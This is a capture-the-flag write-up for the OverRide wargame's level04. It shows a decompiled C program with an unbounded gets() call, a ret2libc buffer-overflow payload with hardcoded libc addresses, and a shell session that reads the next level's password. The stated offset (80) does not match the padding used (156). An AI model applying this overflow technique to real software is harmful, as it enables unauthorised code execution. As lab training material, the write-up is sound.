```C
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int stat_loc; // [esp+1Ch] [ebp-9Ch] BYREF
  char s[128]; // [esp+20h] [ebp-98h] BYREF
  int v6; // [esp+A0h] [ebp-18h]
  int v7; // [esp+A4h] [ebp-14h]
  int v8; // [esp+A8h] [ebp-10h]
  __pid_t v9; // [esp+ACh] [ebp-Ch]

  v9 = fork();
  memset(s, 0, sizeof(s));
  v8 = 0;
  stat_loc = 0;
  if ( v9 )
  {
    do
    {
      wait(&stat_loc);
      v6 = stat_loc;
      if ( (stat_loc & 0x7F) == 0 || (v7 = stat_loc, (char)((stat_loc & 0x7F) + 1) >> 1 > 0) )
      {
        puts("child is exiting...");
        return 0;
      }
      v8 = ptrace(PTRACE_PEEKUSER, v9, 44, 0);
    }
    while ( v8 != 11 );
    puts("no exec() for you");
    kill(v9, 9);
  }
  else
  {
    prctl(1, 1);
    ptrace(PTRACE_TRACEME, 0, 0, 0);
    puts("Give me some shellcode, k");
    gets(s);
  }
  return 0;
}
```

Looking at the source code, it looks like we can overflow the buffer `s` and overwrite the return address. However this overflow happens on the child process

In order to do so we need a few addresses to build our payload. First the offset of our buffer, which we can get by using a pattern-generator. With that we know the offset is 80. Next we need the address of system, exit and our /bin/sh.

```shell
level04@OverRide:~$ python -c 'print "A"*156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"' > /tmp/payload
level04@OverRide:~$ cat /tmp/payload - | ./level04
Give me some shellcode, k
whoami
level05
cat /home/users/level05/.pass
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```